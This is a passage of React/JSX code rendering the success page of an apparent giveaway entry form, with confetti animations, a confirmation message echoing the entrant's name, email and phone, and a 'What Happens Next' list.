              <span style={{ display: "flex", alignItems: "center", justifyContent: "center", gap: "10px" }}>
                <span style={{ width: "16px", height: "16px", border: "2px solid #0a0a0a", borderTopColor: "transparent", borderRadius: "50%", display: "inline-block", animation: "spin 0.8s linear infinite" }} />
                Submitting Entry...
              </span>
            ) : "🎯 Submit My Entry"}
          </button>
        </div>
      </div>
    </div>
  );

  // ============ SUCCESS PAGE ============
  if (step === "success") return (
    <div style={styles.app}>
      <style>{`
        @keyframes float { 0%,100%{transform:translateY(0) scale(1)} 50%{transform:translateY(-20px) scale(1.05)} }
        @keyframes pulse { 0%,100%{opacity:1;transform:scale(1)} 50%{opacity:0.7;transform:scale(1.05)} }
        @keyframes confettiFall { 0%{transform:translateY(-10px) rotate(0deg);opacity:1} 100%{transform:translateY(100vh) rotate(720deg);opacity:0} }
        @keyframes glow { 0%,100%{box-shadow:0 0 20px rgba(247,212,94,0.3)} 50%{box-shadow:0 0 60px rgba(247,212,94,0.7)} }
        @keyframes countUp { from{opacity:0;transform:scale(0.5)} to{opacity:1;transform:scale(1)} }
        button:hover{transform:translateY(-2px)}
      `}</style>

      {[...Array(30)].map((_, i) => (
        <div key={i} style={{
          position: "fixed",
          left: `${Math.random() * 100}%`,
          top: "-20px",
          width: `${Math.random() * 10 + 5}px`,
          height: `${Math.random() * 10 + 5}px`,
          background: ["#f7d45e", "#ff6b9d", "#00c864", "#60a5fa", "#f97316"][Math.floor(Math.random() * 5)],
          borderRadius: Math.random() > 0.5 ? "50%" : "2px",
          animation: `confettiFall ${Math.random() * 4 + 3}s ease-in ${Math.random() * 3}s forwards`,
          zIndex: 10, pointerEvents: "none",
        }} />
      ))}

      <FloatingParticles />

      <div style={{ ...styles.container, paddingTop: "60px", textAlign: "center" }}>
        <div style={{
          fontSize: "80px", marginBottom: "24px",
          animation: "float 3s ease-in-out infinite, glow 2s ease-in-out infinite",
          display: "inline-block",
          filter: "drop-shadow(0 0 30px rgba(247,212,94,0.6))",
        }}>🏆</div>

        <h1 style={{ fontSize: "clamp(28px, 8vw, 42px)", margin: "0 0 12px", ...styles.goldText, lineHeight: 1.2 }}>
          Congratulations!
        </h1>
        <p style={{ fontSize: "18px", color: "rgba(255,255,255,0.8)", marginBottom: "8px", lineHeight: 1.5 }}>
          You're officially in the draw! 🎉
        </p>
        <p style={{ color: "rgba(255,255,255,0.45)", fontSize: "14px", marginBottom: "32px" }}>
          Entry confirmed for <strong style={{ color: "#f7d45e" }}>{form.fullName}</strong>
        </p>

        <div style={{
          ...styles.card,
          background: "rgba(0,200,100,0.08)",
          border: "1px solid rgba(0,200,100,0.3)",
          textAlign: "left",
          animation: "countUp 0.5s ease",
        }}>
          <div style={{ display: "flex", alignItems: "flex-start", gap: "16px" }}>
            <div style={{
              width: "48px", height: "48px", borderRadius: "50%",
              background: "rgba(0,200,100,0.15)",
              display: "flex", alignItems: "center", justifyContent: "center",
              fontSize: "22px", flexShrink: 0,
              animation: "pulse 2s ease-in-out infinite",
            }}>✅</div>
            <div>
              <h3 style={{ margin: "0 0 8px", color: "#00c864", fontSize: "16px" }}>
                You will be notified within 1 day
              </h3>
              <p style={{ margin: 0, color: "rgba(255,255,255,0.5)", fontSize: "13px", lineHeight: 1.6 }}>
                We'll reach out to <strong style={{ color: "rgba(255,255,255,0.8)" }}>{form.email}</strong> and{" "}
                <strong style={{ color: "rgba(255,255,255,0.8)" }}>{form.mobile}</strong> if you're selected as one of our lucky winners.
              </p>
            </div>
          </div>
        </div>

        <div style={styles.card}>
          <h3 style={{ ...styles.goldText, margin: "0 0 18px", fontSize: "16px", textAlign: "left" }}>
            📋 What Happens Next
          </h3>
          {[
            { icon: "🎯", title: "Random Draw", desc: "100 winners selected from all valid entries worldwide" },
            { icon: "📧", title: "Notification", desc: "Winners contacted within 24 hours via email & SMS" },
            { icon: "🚚", title: "Prize Delivery", desc: "Your prize shipped to your provided address" },
          ].map((s, i) => (
            <div key={i} style={{
              display: "flex", gap: "14px", alignItems: "flex-start",
              marginBottom: i < 2 ? "16px" : 0,
              paddingBottom: i < 2 ? "16px" : 0,
              borderBottom: i < 2 ? "1px solid rgba(255,255,255,0.06)" : "none",
            }}>
              <span style={{ fontSize: "22px", flexShrink: 0 }}>{s.icon}</span>
              <div style={{ textAlign: "left" }}>
                <div style={{ fontWeight: "600", fontSize: "14px", marginBottom: "2px" }}>{s.title}</div>
                <div style={{ color: "rgba(255,255,255,0.45)", fontSize: "13px" }}>{s.desc}</div>
              </div>
            </div>
          ))}
        </div>

        <div style={{ ...styles.card, background: "rgba(247,212,94,0.06)", border: "1px solid rgba(247,212,94,0.15)" }}>
          <p style={{ margin: "0 0 16px", color: "rgba(255,255,255,0.6)", fontSize: "14px" }}>
            🌟 Help spread the word and let your friends know about this giveaway!
          </p>
          <button
            onClick={() => setStep("landing")}
            style={{ ...styles.btn, background: "transparent", border: "1px solid rgba(247,212,94,0.4)", color: "#f7d45e" }}
          >
            View Prize Pool Again
          </button>
        </div>

        <p style={{ color: "rgba(255,255,255,0.2)", fontSize: "11px", marginTop: "20px", lineHeight: 1.5 }}>
          Good luck! · Entry ID: {Math.random().toString(36).substr(2, 9).toUpperCase()}
        </p>
      </div>
    </div>
  );
}
